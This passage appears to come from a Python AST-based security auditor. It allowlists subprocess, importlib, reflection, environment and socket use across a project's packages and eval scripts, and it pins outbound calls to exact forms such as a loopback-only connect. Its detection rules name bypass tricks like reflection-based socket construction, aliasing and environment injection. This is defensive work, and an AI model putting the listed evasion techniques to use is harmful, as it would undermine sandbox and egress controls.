                            (kw.value for kw in node.keywords if kw.arg == "args"), None
                        )
                        if rel_posix == "packages/spine/proof/tsa.py":
                            ok_sub = (
                                fn.attr == "run"
                                and isinstance(cmd_arg, ast.List)
                                and len(cmd_arg.elts) >= 2
                                and isinstance(cmd_arg.elts[0], ast.Name)
                                and cmd_arg.elts[0].id == "OPENSSL"
                                and isinstance(cmd_arg.elts[1], ast.Constant)
                                and cmd_arg.elts[1].value in ("ts", "cms")
                            )
                        elif rel_posix == "packages/spine/proof/verify.py":
                            ok_sub = (
                                fn.attr == "run"
                                and isinstance(cmd_arg, ast.List)
                                and len(cmd_arg.elts) >= 2
                                and isinstance(cmd_arg.elts[0], ast.Constant)
                                and cmd_arg.elts[0].value == "openssl"
                                and isinstance(cmd_arg.elts[1], ast.Constant)
                                and cmd_arg.elts[1].value == "ts"
                            )
                        elif rel_posix == "packages/spine/store/anchor.py":
                            ok_sub = (
                                fn.attr == "run"
                                and isinstance(cmd_arg, ast.List)
                                and len(cmd_arg.elts) >= 2
                                and isinstance(cmd_arg.elts[0], ast.Constant)
                                and cmd_arg.elts[0].value == "openssl"
                                and isinstance(cmd_arg.elts[1], ast.Constant)
                                and cmd_arg.elts[1].value in ("ts", "storeutl", "x509")
                            )
                        elif rel_posix == "evals/run_evals.py":
                            ok_sub = (
                                fn.attr == "run"
                                and func_node is not None
                                and func_node.name == "run_command_list"
                                and cmd_arg is not None
                                and ast.unparse(cmd_arg) == "shlex.split(cmd)"
                            )
                        elif rel_posix == "evals/statespec_shards.py":
                            ok_sub = (
                                (
                                    fn.attr == "Popen"
                                    and func_node is not None
                                    and func_node.name == "run_shard"
                                    and isinstance(cmd_arg, ast.Name)
                                    and cmd_arg.id == "command"
                                )
                                or (
                                    fn.attr == "run"
                                    and func_node is not None
                                    and func_node.name == "sweep"
                                    and isinstance(cmd_arg, ast.List)
                                    and len(cmd_arg.elts) >= 2
                                    and isinstance(cmd_arg.elts[0], ast.Constant)
                                    and cmd_arg.elts[0].value == "docker"
                                    and isinstance(cmd_arg.elts[1], ast.Constant)
                                    and cmd_arg.elts[1].value == "rm"
                                )
                            )
                        elif rel_posix == "evals/tranche/canary62.py":
                            ok_sub = (
                                fn.attr == "run"
                                and isinstance(cmd_arg, ast.List)
                                and len(cmd_arg.elts) == 2
                                and isinstance(cmd_arg.elts[0], ast.Constant)
                                and cmd_arg.elts[0].value == "bash"
                                and ast.unparse(cmd_arg.elts[1]) == "str(REPO / 'evals/tranche/run62.sh')"
                            )
                        else:
                            # Including packages/spine/worker.py (exception-type only, ZERO exec!)
                            ok_sub = False
                        if not ok_sub:
                            findings.append(
                                f"{rel_posix}:L{node.lineno}: unallowlisted subprocess.{fn.attr}() invocation"
                            )
                # Audit importlib calls in the 3 allowlisted eval files
                if isinstance(fn, ast.Attribute) and fn.attr == "import_module":
                    arg_vals, arg_dyn = (
                        _resolve_str_values(node.args[0], str_env) if node.args else (set(), True)
                    )
                    if not (
                        rel_posix == "evals/tranche/adversarial_eval.py"
                        and not arg_dyn
                        and arg_vals == {"evals.tranche.adversarial_corpus_loader"}
                    ):
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: unallowlisted importlib.import_module({arg_vals!r})"
                        )
                if isinstance(fn, ast.Attribute) and fn.attr == "spec_from_file_location":
                    arg_vals, arg_dyn = (
                        _resolve_str_values(node.args[0], str_env) if node.args else (set(), True)
                    )
                    # Pin BOTH args[0] ("corpus_harness_seam") AND args[1] (exact corpus_harness.py path expr)!
                    arg1_ok = False
                    if len(node.args) >= 2:
                        arg1_src = ast.unparse(node.args[1])
                        if rel_posix == "evals/tranche/honesty.py":
                            # Verify harness_path is bound to exact repo-relative packages/spine/tests/corpus_harness.py
                            hp_expr = expr_env.get("harness_path")
                            arg1_ok = (
                                arg1_src == "harness_path"
                                and hp_expr is not None
                                and ast.unparse(hp_expr)
                                == "Path(__file__).resolve().parents[2] / 'packages' / 'spine' / 'tests' / 'corpus_harness.py'"
                            )
                        elif rel_posix == "evals/tranche/run_tranche.py":
                            repo_expr = expr_env.get("REPO")
                            arg1_ok = (
                                arg1_src
                                == "pathlib.Path(REPO) / 'packages' / 'spine' / 'tests' / 'corpus_harness.py'"
                                and repo_expr is not None
                                and ast.unparse(repo_expr)
                                == "str(pathlib.Path(__file__).resolve().parents[2])"
                                and _count_name_bindings(tree, "REPO") == 1
                            )
                    if not (
                        rel_posix in ("evals/tranche/honesty.py", "evals/tranche/run_tranche.py")
                        and not arg_dyn
                        and arg_vals == {"corpus_harness_seam"}
                        and arg1_ok
                    ):
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: unallowlisted spec_from_file_location({arg_vals!r}, ...)"
                        )
                # Unconditional reflection/code-exec ban
                if isinstance(fn, ast.Name):
                    effective = alias_env.get(fn.id, fn.id)
                    if fn.id in FORBIDDEN_BUILTINS or effective in FORBIDDEN_BUILTINS:
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: forbidden reflection/exec builtin {fn.id}()"
                        )
                    if fn.id == "vars" or effective == "vars":
                        site = (rel_posix, func_node.name if func_node else "<module>")
                        if site not in ALLOWED_VARS_SITES:
                            findings.append(
                                f"{rel_posix}:L{node.lineno}: forbidden vars() call outside audited sites"
                            )
                    if fn.id == "getattr" or effective == "getattr":
                        if len(node.args) < 2:
                            findings.append(f"{rel_posix}:L{node.lineno}: malformed getattr()")
                        else:
                            obj_node, attr_node = node.args[0], node.args[1]
                            attr_vals, attr_dyn = _resolve_str_values(attr_node, str_env)
                            if attr_dyn or not attr_vals:
                                # Fail closed on dynamic/unresolvable getattr() outside exact (file, func, receiver_Name) sites!
                                fn_nm = func_node.name if func_node else "<module>"
                                site_ok = (
                                    isinstance(obj_node, ast.Name)
                                    and obj_node.id not in local_mod_aliases
                                    and (rel_posix, fn_nm, obj_node.id) in ALLOWED_DYNAMIC_GETATTR_SITES
                                )
                                if not site_ok:
                                    findings.append(
                                        f"{rel_posix}:L{node.lineno}: unresolvable/dynamic getattr() refused"
                                    )
                            else:
                                for av in attr_vals:
                                    if av in FORBIDDEN_GETATTR_NAMES:
                                        findings.append(
                                            f"{rel_posix}:L{node.lineno}: forbidden getattr(..., {av!r})"
                                        )
                                    elif av.startswith("__") and av.endswith("__"):
                                        if (rel_posix, av) not in ALLOWED_DUNDER_GETATTR_SITES:
                                            findings.append(
                                                f"{rel_posix}:L{node.lineno}: forbidden dunder getattr(..., {av!r})"
                                            )
                                    elif isinstance(obj_node, ast.Name) and obj_node.id in local_mod_aliases:
                                        # Allow only audited `getattr(os, "O_NONBLOCK", 0)`
                                        if not (rel_posix == "packages/spine/store/anchor.py" and av == "O_NONBLOCK"):
                                            findings.append(
                                                f"{rel_posix}:L{node.lineno}: forbidden module getattr({obj_node.id}, {av!r})"
                                            )

                    # dict(store=True), dict(zip(keys, vals)), dict([('store', True)])
                    if fn.id == "dict":
                        for kw in node.keywords:
                            if kw.arg:
                                _check_training_key_value(rel_posix, node.lineno, {kw.arg}, kw.value, findings)
                        if len(node.args) == 1:
                            arg0 = node.args[0]
                            if (
                                isinstance(arg0, ast.Call)
                                and isinstance(arg0.func, ast.Name)
                                and arg0.func.id == "zip"
                                and len(arg0.args) >= 2
                            ):
                                kseq = _resolve_seq_of_strings(arg0.args[0], str_env, seq_env)
                                v_arg = arg0.args[1]
                                v_elts = v_arg.elts if isinstance(v_arg, (ast.List, ast.Tuple)) else None
                                if kseq:
                                    for idx_z, kset in enumerate(kseq):
                                        vnode = v_elts[idx_z] if (v_elts and idx_z < len(v_elts)) else ast.Constant(True)
                                        _check_training_key_value(rel_posix, node.lineno, kset, vnode, findings)
                            elif isinstance(arg0, (ast.List, ast.Tuple)):
                                for elt in arg0.elts:
                                    if isinstance(elt, (ast.List, ast.Tuple)) and len(elt.elts) == 2:
                                        kvals, _ = _resolve_str_values(elt.elts[0], str_env, seq_env=seq_env)
                                        _check_training_key_value(rel_posix, node.lineno, kvals, elt.elts[1], findings)

                # P1-1: Audit `.setdefault(k, v)` and `.update(**kw)` / `.update([(k, v)])` / `.update({...})`
                if isinstance(fn, ast.Attribute) and fn.attr == "setdefault" and len(node.args) >= 2:
                    kvals, _ = _resolve_str_values(node.args[0], str_env, seq_env=seq_env)
                    _check_training_key_value(rel_posix, node.lineno, kvals, node.args[1], findings)
                if isinstance(fn, ast.Attribute) and fn.attr == "update":
                    for kw in node.keywords:
                        if kw.arg:
                            _check_training_key_value(rel_posix, node.lineno, {kw.arg}, kw.value, findings)
                    if len(node.args) == 1 and isinstance(node.args[0], (ast.List, ast.Tuple)):
                        for elt in node.args[0].elts:
                            if isinstance(elt, (ast.List, ast.Tuple)) and len(elt.elts) == 2:
                                kvals, _ = _resolve_str_values(elt.elts[0], str_env, seq_env=seq_env)
                                _check_training_key_value(rel_posix, node.lineno, kvals, elt.elts[1], findings)

                # dict.fromkeys(keys, val)
                if (
                    isinstance(fn, ast.Attribute)
                    and fn.attr == "fromkeys"
                    and isinstance(fn.value, ast.Name)
                    and fn.value.id == "dict"
                    and len(node.args) >= 1
                ):
                    kseq = _resolve_seq_of_strings(node.args[0], str_env, seq_env)
                    vnode = node.args[1] if len(node.args) >= 2 else ast.Constant(None)
                    if kseq:
                        for kset in kseq:
                            _check_training_key_value(rel_posix, node.lineno, kset, vnode, findings)

                # Forbid evals accessing `client.stream_call`
                if (
                    isinstance(fn, ast.Attribute)
                    and fn.attr == "stream_call"
                    and rel_posix != "packages/spine/understand/provider.py"
                ):
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden call to .stream_call()"
                    )

                # Forbid `evals/tranche/adversarial_eval.py` opening HTTPConnection/HTTPSConnection
                if (
                    rel_posix == "evals/tranche/adversarial_eval.py"
                    and isinstance(fn, ast.Attribute)
                    and fn.attr in ("HTTPConnection", "HTTPSConnection")
                ):
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: adversarial_eval.py may not construct {fn.attr}"
                    )

                # Track file-write calls for Invariant D
                if tree_kind == "packages":
                    is_write, path_arg, wkind = _classify_file_write_call(
                        node, str_env, alias_env, expr_env,
                        rel_posix=rel_posix,
                        func_name=func_node.name if func_node else "<module>",
                    )
                    if is_write:
                        writes_found.append((node, path_arg, wkind, func_node))

            for child in ast.iter_child_nodes(node):
                _walk_own(child)

        for stmt in stmts:
            _walk_own(stmt)
        return writes_found

    all_writes = _scan_scope(
        tree.body, None, mod_str_env, mod_seq_env, mod_alias_env, module_alias_names
    )

    # ── Pass C: Invariant D — Closed Positive Persistence / File-Write Allowlist Across ALL packages/ ──
    if tree_kind == "packages" and all_writes:
        for write_call, path_arg, wkind, enclosing_func in all_writes:
            fname = enclosing_func.name if enclosing_func is not None else "<module>"
            # Audited exception 1: exact audited non-tempdir persistence sites
            if (rel_posix, fname) in ALLOWED_NON_TEMPDIR_PERSISTENCE_SITES:
                continue
            # Audited exception 2: zero-arg `with tempfile.TemporaryDirectory() as d:`
            # in audited functions of `worker.py`, `store/anchor.py`, `proof/verify.py`!
            # Also require module-level `tempfile` not to be shadowed!
            if (
                mod_alias_env.get("tempfile") == "tempfile"
                and _count_name_bindings(tree, "tempfile") == 1
                and _is_audited_ephemeral_tempdir_write(rel_posix, enclosing_func, write_call, path_arg)
            ):
                continue
            tbl_note = (
                f" (person-data tables {sorted(person_tables_referenced)})"
                if person_tables_referenced
                else ""
            )
            findings.append(
                f"{rel_posix}:L{write_call.lineno}: Invariant D — unallowlisted persistence/file write ({wkind}) "
                f"in {fname}(){tbl_note}"
            )

    return findings


# ---------------------------------------------------------------------------
# 5. Dedicated Fail-Closed AST Audits for All 5 Audited Non-Model Egress Seams
# ---------------------------------------------------------------------------

def _check_no_os_environ_mutation(tree: ast.AST, rel_posix: str, findings: list[str]) -> None:
    """Enforce exhaustive read-only Load invariant on `os.environ`, ban `os.environb` & `os.putenv`/`unsetenv`."""
    def _is_os_environ(n: ast.AST) -> bool:
        return (
            isinstance(n, ast.Attribute)
            and isinstance(n.value, ast.Name)
            and n.value.id == "os"
            and n.attr == "environ"
        )

    allowed_environ_ids: set[int] = set()
    for node in ast.walk(tree):
        # Strictly allow ONLY `os.environ.get(...)` and `dict(os.environ, ...)`!
        if isinstance(node, ast.Call):
            if (
                isinstance(node.func, ast.Attribute)
                and node.func.attr == "get"
                and _is_os_environ(node.func.value)
            ):
                allowed_environ_ids.add(id(node.func.value))
            elif (
                isinstance(node.func, ast.Name)
                and node.func.id == "dict"
                and len(node.args) == 1
                and _is_os_environ(node.args[0])
            ):
                allowed_environ_ids.add(id(node.args[0]))

    for node in ast.walk(tree):
        if isinstance(node, ast.Attribute) and node.attr == "environb":
            findings.append(f"{rel_posix}:L{node.lineno}: forbidden os.environb reference")
        elif isinstance(node, ast.Name) and node.id == "environb":
            findings.append(f"{rel_posix}:L{node.lineno}: forbidden environb reference")
        elif _is_os_environ(node) and id(node) not in allowed_environ_ids:
            findings.append(
                f"{rel_posix}:L{node.lineno}: forbidden non-read-only/aliased os.environ reference"
            )
        elif isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute):
            if (
                isinstance(node.func.value, ast.Name)
                and node.func.value.id == "os"
                and node.func.attr in ("putenv", "unsetenv")
            ):
                findings.append(f"{rel_posix}:L{node.lineno}: forbidden os.{node.func.attr}()")


def _check_exact_seam_imports(
    tree: ast.AST,
    rel_posix: str,
    *,
    gated_roots: frozenset[str],
    allowed_import_forms: frozenset[str],
    allowed_from_forms: frozenset[tuple[str, tuple[str, ...]]],
    findings: list[str],
) -> None:
    """Enforce exact canonical import forms (no aliasing, no from-import bypasses) for seam modules."""
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            for a in node.names:
                top = a.name.split(".")[0]
                if top in gated_roots or a.name in gated_roots:
                    if a.asname is not None or a.name not in allowed_import_forms:
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: unallowlisted seam import `import {a.name}"
                            + (f" as {a.asname}`" if a.asname else "`")
                        )
        elif isinstance(node, ast.ImportFrom):
            mod = node.module or ""
            top = mod.split(".")[0] if mod else ""
            names = tuple(a.name for a in node.names)
            touches = (
                top in gated_roots
                or mod in gated_roots
                or any(n in gated_roots for n in names)
            )
            if touches:
                has_alias = any(a.asname is not None for a in node.names)
                if has_alias or (mod, names) not in allowed_from_forms:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: unallowlisted seam from-import `from {mod} import {list(names)}`"
                    )


def audit_canary62_source(source_text: str, rel_posix: str = "evals/tranche/canary62.py") -> list[str]:
    findings = scan_python_source(source_text, rel_posix, tree_kind="evals", forbid_test_imports=True)
    try:
        tree = ast.parse(source_text, filename=rel_posix)
    except SyntaxError:
        return findings

    _check_exact_seam_imports(
        tree, rel_posix,
        gated_roots=frozenset({"urllib", "subprocess", "socket", "http"}),
        allowed_import_forms=frozenset({"urllib.request", "subprocess"}),
        allowed_from_forms=frozenset(),
        findings=findings,
    )
    _check_no_os_environ_mutation(tree, rel_posix, findings)

    # Pin `REPO = pathlib.Path(__file__).resolve().parents[2]` strictly once (P0-4):
    repo_assigns = [
        st for st in tree.body
        if isinstance(st, ast.Assign)
        and len(st.targets) == 1
        and isinstance(st.targets[0], ast.Name)
        and st.targets[0].id == "REPO"
        and ast.unparse(st.value) == "pathlib.Path(__file__).resolve().parents[2]"
    ]
    if len(repo_assigns) != 1 or _count_name_bindings(tree, "REPO") != 1:
        findings.append(f"{rel_posix}: REPO must be bound strictly once as pathlib.Path(__file__).resolve().parents[2]")

    reachable_fn: ast.FunctionDef | None = None
    for node in tree.body:
        if isinstance(node, ast.FunctionDef) and node.name == "_reachable":
            reachable_fn = node

    if reachable_fn is None:
        findings.append(f"{rel_posix}: missing _reachable() function")
        return findings

    # Exhaustively audit EVERY reference to `urllib` anywhere in canary62.py (not just Call.func unparse!)
    reachable_nodes = set(ast.walk(reachable_fn))
    for node in ast.walk(tree):
        if isinstance(node, ast.Name) and isinstance(node.ctx, ast.Load) and node.id == "urllib":
            if node not in reachable_nodes:
                findings.append(f"{rel_posix}:L{node.lineno}: urllib referenced outside _reachable()")

    # Exhaustively audit EVERY reference to `subprocess` anywhere in canary62.py (catches Popen, aliasing, BASH_ENV, etc.)
    main_fn = next(
        (n for n in tree.body if isinstance(n, ast.FunctionDef) and n.name == "main"),
        None,
    )
    subprocess_call_value_ids: set[int] = set()
    allowed_env_load_ids: set[int] = set()
    for node in ast.walk(tree):
        if (
            isinstance(node, ast.Call)
            and isinstance(node.func, ast.Attribute)
            and isinstance(node.func.value, ast.Name)
            and node.func.value.id == "subprocess"
        ):
            subprocess_call_value_ids.add(id(node.func.value))
            if not (
                node.func.attr == "run"
                and len(node.args) == 1
                and not _has_star_args_or_kwargs(node)
                and isinstance(node.args[0], ast.List)
                and len(node.args[0].elts) == 2
                and isinstance(node.args[0].elts[0], ast.Constant)
                and node.args[0].elts[0].value == "bash"
                and ast.unparse(node.args[0].elts[1]) == "str(REPO / 'evals/tranche/run62.sh')"
            ):
                findings.append(
                    f"{rel_posix}:L{node.lineno}: unallowlisted subprocess.{node.func.attr}() in canary62.py"
                )
            for kw in node.keywords:
                if kw.arg not in ("capture_output", "text", "env"):
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: unallowlisted subprocess.run kwarg {kw.arg!r} in canary62.py"
                    )
                elif kw.arg == "env":
                    if isinstance(kw.value, ast.Name) and kw.value.id == "env":
                        allowed_env_load_ids.add(id(kw.value))
                    else:
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: canary62.py subprocess.run env= must pass exact `env` variable"
                        )
    if main_fn is not None:
        env_assigns = [
            n for n in ast.walk(main_fn)
            if isinstance(n, ast.Assign)
            and len(n.targets) == 1
            and isinstance(n.targets[0], ast.Name)
            and n.targets[0].id == "env"
            and ast.unparse(n.value) == "dict(os.environ, TRANCHE_OUT=str(out))"
        ]
        if len(env_assigns) != 1 or _count_name_bindings(main_fn, "env") != 1:
            findings.append(
                f"{rel_posix}: main() must bind `env = dict(os.environ, TRANCHE_OUT=str(out))` strictly once (BASH_ENV refused)"
            )
        for node in ast.walk(main_fn):
            if (
                isinstance(node, ast.Name)
                and isinstance(node.ctx, ast.Load)
                and node.id == "env"
                and id(node) not in allowed_env_load_ids
            ):
                findings.append(
                    f"{rel_posix}:L{node.lineno}: forbidden mutation/extra Load of `env` in canary62.py"
                )
    for node in ast.walk(tree):
        if (
            isinstance(node, ast.Name)
            and isinstance(node.ctx, ast.Load)
            and node.id == "subprocess"
            and id(node) not in subprocess_call_value_ids
        ):
            findings.append(
                f"{rel_posix}:L{node.lineno}: unallowlisted reference/aliasing of subprocess in canary62.py"
            )

    # Inside `_reachable`: exact single GET Request to https://api.fireworks.ai/inference/v1/models
    # and `req` MUST be referenced ONLY ONCE — strictly as the first arg to `urllib.request.urlopen(req, ...)`.
    req_calls: list[ast.Call] = []
    urlopen_calls: list[ast.Call] = []
    req_var_names: set[str] = set()
    str_env, _, _ = _build_scope_envs(reachable_fn.body)

    for node in ast.walk(reachable_fn):
        if isinstance(node, ast.Assign) and isinstance(node.value, ast.Call):
            if ast.unparse(node.value.func) == "urllib.request.Request":
                for t in node.targets:
                    if isinstance(t, ast.Name):
                        req_var_names.add(t.id)
        if isinstance(node, ast.Call):
            fn_src = ast.unparse(node.func)
            if fn_src == "urllib.request.Request":
                req_calls.append(node)
            elif fn_src == "urllib.request.urlopen":
                urlopen_calls.append(node)

    if len(req_calls) != 1 or len(urlopen_calls) != 1 or len(req_var_names) != 1:
        findings.append(
            f"{rel_posix}: _reachable must contain exactly 1 Request binding and 1 urlopen call"
        )
        return findings

    rc = req_calls[0]
    url_vals, url_dyn = _resolve_str_values(rc.args[0], str_env) if rc.args else (set(), True)
    if url_dyn or url_vals != {"https://api.fireworks.ai/inference/v1/models"}:
        findings.append(
            f"{rel_posix}:L{rc.lineno}: _reachable Request URL must be exact fireworks /models literal, got {url_vals!r}"
        )
    if len(rc.args) > 1:
        findings.append(f"{rel_posix}:L{rc.lineno}: _reachable Request must not pass positional data/body")
    for kw in rc.keywords:
        if kw.arg is None:
            findings.append(f"{rel_posix}:L{rc.lineno}: **kwargs forbidden in _reachable Request")
        elif kw.arg == "data" and not (isinstance(kw.value, ast.Constant) and kw.value.value is None):
            findings.append(f"{rel_posix}:L{rc.lineno}: _reachable Request must not pass data=")
        elif kw.arg == "method":
            mvals, mdyn = _resolve_str_values(kw.value, str_env)
            if mdyn or mvals != {"GET"}:
                findings.append(f"{rel_posix}:L{rc.lineno}: _reachable Request method must be GET")
        elif kw.arg == "headers":
            if ast.unparse(kw.value) != "{'Authorization': f'Bearer {key}'}":
                findings.append(
                    f"{rel_posix}:L{rc.lineno}: _reachable Request headers must be exact {{'Authorization': f'Bearer {{key}}'}}"
                )
        elif kw.arg not in ("headers", "data", "method"):
            findings.append(f"{rel_posix}:L{rc.lineno}: unallowlisted Request kwarg {kw.arg!r}")
    key_assigns = [
        n for n in ast.walk(reachable_fn)
        if isinstance(n, ast.Assign)
        and len(n.targets) == 1
        and isinstance(n.targets[0], ast.Name)
        and n.targets[0].id == "key"
        and ast.unparse(n.value) == "os.environ.get('FIREWORKS_API_KEY', '').strip()"
    ]
    if len(key_assigns) != 1 or _count_name_bindings(reachable_fn, "key") != 1:
        findings.append(
            f"{rel_posix}: _reachable() must bind `key = os.environ.get('FIREWORKS_API_KEY', '').strip()` strictly once"
        )

    uc = urlopen_calls[0]
    if not (
        len(uc.args) == 1
        and isinstance(uc.args[0], ast.Name)
        and uc.args[0].id in req_var_names
    ):
        findings.append(f"{rel_posix}:L{uc.lineno}: urlopen must pass ONLY (req, timeout=...) with zero positional data")
        return findings
    for kw in uc.keywords:
        if kw.arg != "timeout":
            findings.append(f"{rel_posix}:L{uc.lineno}: unallowlisted urlopen kwarg {kw.arg!r} (data= forbidden)")

    # Exact 2 `urllib` loads inside `_reachable` (strictly rc.func and uc.func — catches build_opener().open(...)!)
    urllib_loads = [
        n for n in ast.walk(reachable_fn)
        if isinstance(n, ast.Name) and isinstance(n.ctx, ast.Load) and n.id == "urllib"
    ]
    allowed_urllib_ids = {id(rc.func.value.value), id(uc.func.value.value)}
    if len(urllib_loads) != 2 or {id(n) for n in urllib_loads} != allowed_urllib_ids:
        findings.append(
            f"{rel_posix}: _reachable must contain EXACTLY 2 urllib loads (Request + urlopen), found {len(urllib_loads)}"
        )

    # Require `req` to appear in Load context ONLY as `uc.args[0]` (blocks `r2 = req`, `req.full_url = ...`, etc.!)
    req_loads = [
        n for n in ast.walk(reachable_fn)
        if isinstance(n, ast.Name) and isinstance(n.ctx, ast.Load) and n.id in req_var_names
    ]
    if len(req_loads) != 1 or req_loads[0] is not uc.args[0]:
        findings.append(
            f"{rel_posix}: Request variable {sorted(req_var_names)} must be referenced ONLY as urlopen(req, ...)"
        )
    return findings


def audit_alert_port_source(source_text: str, rel_posix: str = "packages/spine/operations/alert_port.py") -> list[str]:
    findings = scan_python_source(source_text, rel_posix, tree_kind="packages", forbid_test_imports=True)
    try:
        tree = ast.parse(source_text, filename=rel_posix)
    except SyntaxError:
        return findings

    _check_exact_seam_imports(
        tree, rel_posix,
        gated_roots=frozenset({"socket", "urllib", "http", "subprocess"}),
        allowed_import_forms=frozenset({"socket"}),
        allowed_from_forms=frozenset(),
        findings=findings,
    )

    allowed_socket_name_ids: set[int] = set()
    ap_call_func_ids: set[int] = {id(n.func) for n in ast.walk(tree) if isinstance(n, ast.Call)}
    socket_calls = 0
    connect_calls = 0
    for node in ast.walk(tree):
        # Close B4.4 (`type(sock)(2, 1)` AF_INET construction via `type()` or `.__class__`)!
        if isinstance(node, ast.Name) and isinstance(node.ctx, ast.Load) and node.id == "type":
            findings.append(f"{rel_posix}:L{node.lineno}: forbidden `type(...)` reflection in alert_port.py")
        if isinstance(node, ast.Attribute) and node.attr == "__class__":
            findings.append(f"{rel_posix}:L{node.lineno}: forbidden `.__class__` reflection in alert_port.py")
        if (
            isinstance(node, ast.Attribute)
            and isinstance(node.ctx, ast.Load)
            and node.attr in ("connect", "connect_ex", "sendto", "sendmsg")
            and id(node) not in ap_call_func_ids
        ):
            findings.append(f"{rel_posix}:L{node.lineno}: forbidden non-call reference .{node.attr} in alert_port.py")
        if isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute):
            if isinstance(node.func.value, ast.Name) and node.func.value.id == "socket":
                if (
                    node.func.attr == "socket"
                    and len(node.args) == 2
                    and not node.keywords
                    and ast.unparse(node.args[0]) == "socket.AF_UNIX"
                    and ast.unparse(node.args[1]) == "socket.SOCK_STREAM"
                ):
                    socket_calls += 1
                    allowed_socket_name_ids.add(id(node.func.value))
                    allowed_socket_name_ids.add(id(node.args[0].value))
                    allowed_socket_name_ids.add(id(node.args[1].value))
                else:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: alert_port.py must only call socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)"
                    )
            if node.func.attr in ("connect", "connect_ex", "sendto", "sendmsg"):
                if node.func.attr != "connect":
                    findings.append(f"{rel_posix}:L{node.lineno}: forbidden socket.{node.func.attr}() in alert_port.py")
                else:
                    connect_calls += 1
                    if not (
                        len(node.args) == 1
                        and not node.keywords
                        and ast.unparse(node.args[0]) == "self.path"
                    ):
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: alert_port.py connect() must target self.path only"
                        )
    # Refuse ANY other Load reference to `socket` (catches `s = socket`, `socket.create_connection`, etc.)
    for node in ast.walk(tree):
        if (
            isinstance(node, ast.Name)
            and isinstance(node.ctx, ast.Load)
            and node.id == "socket"
            and id(node) not in allowed_socket_name_ids
        ):
            findings.append(f"{rel_posix}:L{node.lineno}: unallowlisted socket reference in alert_port.py")
    if socket_calls != 1 or connect_calls != 1:
        findings.append(
            f"{rel_posix}: expected exact 1 AF_UNIX socket + 1 self.path connect() (got {socket_calls}, {connect_calls})"
        )
    return findings


def audit_wire_transport_source(source_text: str, rel_posix: str = "packages/spine/notify/wire_transport.py") -> list[str]:
    findings = scan_python_source(source_text, rel_posix, tree_kind="packages", forbid_test_imports=True)
    try:
        tree = ast.parse(source_text, filename=rel_posix)
    except SyntaxError:
        return findings

    _check_exact_seam_imports(
        tree, rel_posix,
        gated_roots=frozenset({"socket", "urllib", "http", "subprocess"}),
        allowed_import_forms=frozenset({"socket"}),
        allowed_from_forms=frozenset(),
        findings=findings,
    )

    loopback_defs: list[str] = []
    for stmt in tree.body:
        if isinstance(stmt, ast.Assign):
            for t in stmt.targets:
                if isinstance(t, ast.Name) and t.id == "LOOPBACK":
                    if isinstance(stmt.value, ast.Constant) and stmt.value.value == "127.0.0.1":
                        loopback_defs.append("127.0.0.1")
                    else:
                        findings.append(f"{rel_posix}:L{stmt.lineno}: LOOPBACK must be literal '127.0.0.1'")
    if loopback_defs != ["127.0.0.1"]:
        findings.append(f"{rel_posix}: LOOPBACK must be defined exactly once as '127.0.0.1'")

    # Check ALL binding forms for LOOPBACK shadowing: Name(Store), ast.arg, MatchAs/Star/Mapping, ExceptHandler, def/class/alias!
    rebinds = _count_name_bindings(tree, "LOOPBACK")
    if rebinds != 1:
        findings.append(f"{rel_posix}: LOOPBACK must never be reassigned or shadowed (found {rebinds} bindings)")

    allowed_socket_name_ids: set[int] = set()
    wt_call_func_ids: set[int] = {id(n.func) for n in ast.walk(tree) if isinstance(n, ast.Call)}
    connect_calls = 0
    for node in ast.walk(tree):
        if isinstance(node, ast.Name) and isinstance(node.ctx, ast.Load) and node.id == "type":
            findings.append(f"{rel_posix}:L{node.lineno}: forbidden `type(...)` reflection in wire_transport.py")
        if isinstance(node, ast.Attribute) and node.attr == "__class__":
            findings.append(f"{rel_posix}:L{node.lineno}: forbidden `.__class__` reflection in wire_transport.py")
        # Forbid ANY non-call attribute load of connect/connect_ex/sendto/sendmsg (closes `c = s.connect; c(...)`)
        if (
            isinstance(node, ast.Attribute)
            and isinstance(node.ctx, ast.Load)
            and node.attr in ("connect", "connect_ex", "sendto", "sendmsg")
            and id(node) not in wt_call_func_ids
        ):
            findings.append(
                f"{rel_posix}:L{node.lineno}: forbidden non-call reference/aliasing of .{node.attr} in wire_transport.py"
            )
        if isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute):
            if isinstance(node.func.value, ast.Name) and node.func.value.id == "socket":
                if (
                    node.func.attr == "socket"
                    and len(node.args) == 2
                    and not node.keywords
                    and ast.unparse(node.args[0]) == "socket.AF_INET"
                    and ast.unparse(node.args[1]) == "socket.SOCK_STREAM"
                ):
                    allowed_socket_name_ids.add(id(node.func.value))
                    allowed_socket_name_ids.add(id(node.args[0].value))
                    allowed_socket_name_ids.add(id(node.args[1].value))
                else:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: wire_transport.py must only call socket.socket(socket.AF_INET, socket.SOCK_STREAM)"
                    )
            if node.func.attr in ("connect", "connect_ex", "sendto", "sendmsg"):
                if node.func.attr != "connect":
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden socket.{node.func.attr}() in wire_transport.py"
                    )
                    continue
                connect_calls += 1
                if not (
                    len(node.args) == 1
                    and isinstance(node.args[0], ast.Tuple)
                    and len(node.args[0].elts) == 2
                    and isinstance(node.args[0].elts[0], ast.Name)
                    and node.args[0].elts[0].id == "LOOPBACK"
                ):
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: wire_transport connect() must target (LOOPBACK, port) only"
                    )
    for node in ast.walk(tree):
        if (
            isinstance(node, ast.Name)
            and isinstance(node.ctx, ast.Load)
            and node.id == "socket"
            and id(node) not in allowed_socket_name_ids
        ):
            findings.append(f"{rel_posix}:L{node.lineno}: unallowlisted socket reference in wire_transport.py")
    if connect_calls != 1:
        findings.append(f"{rel_posix}: expected exactly 1 audited LOOPBACK connect() call, found {connect_calls}")
    return findings


def audit_oidc_and_session_source(
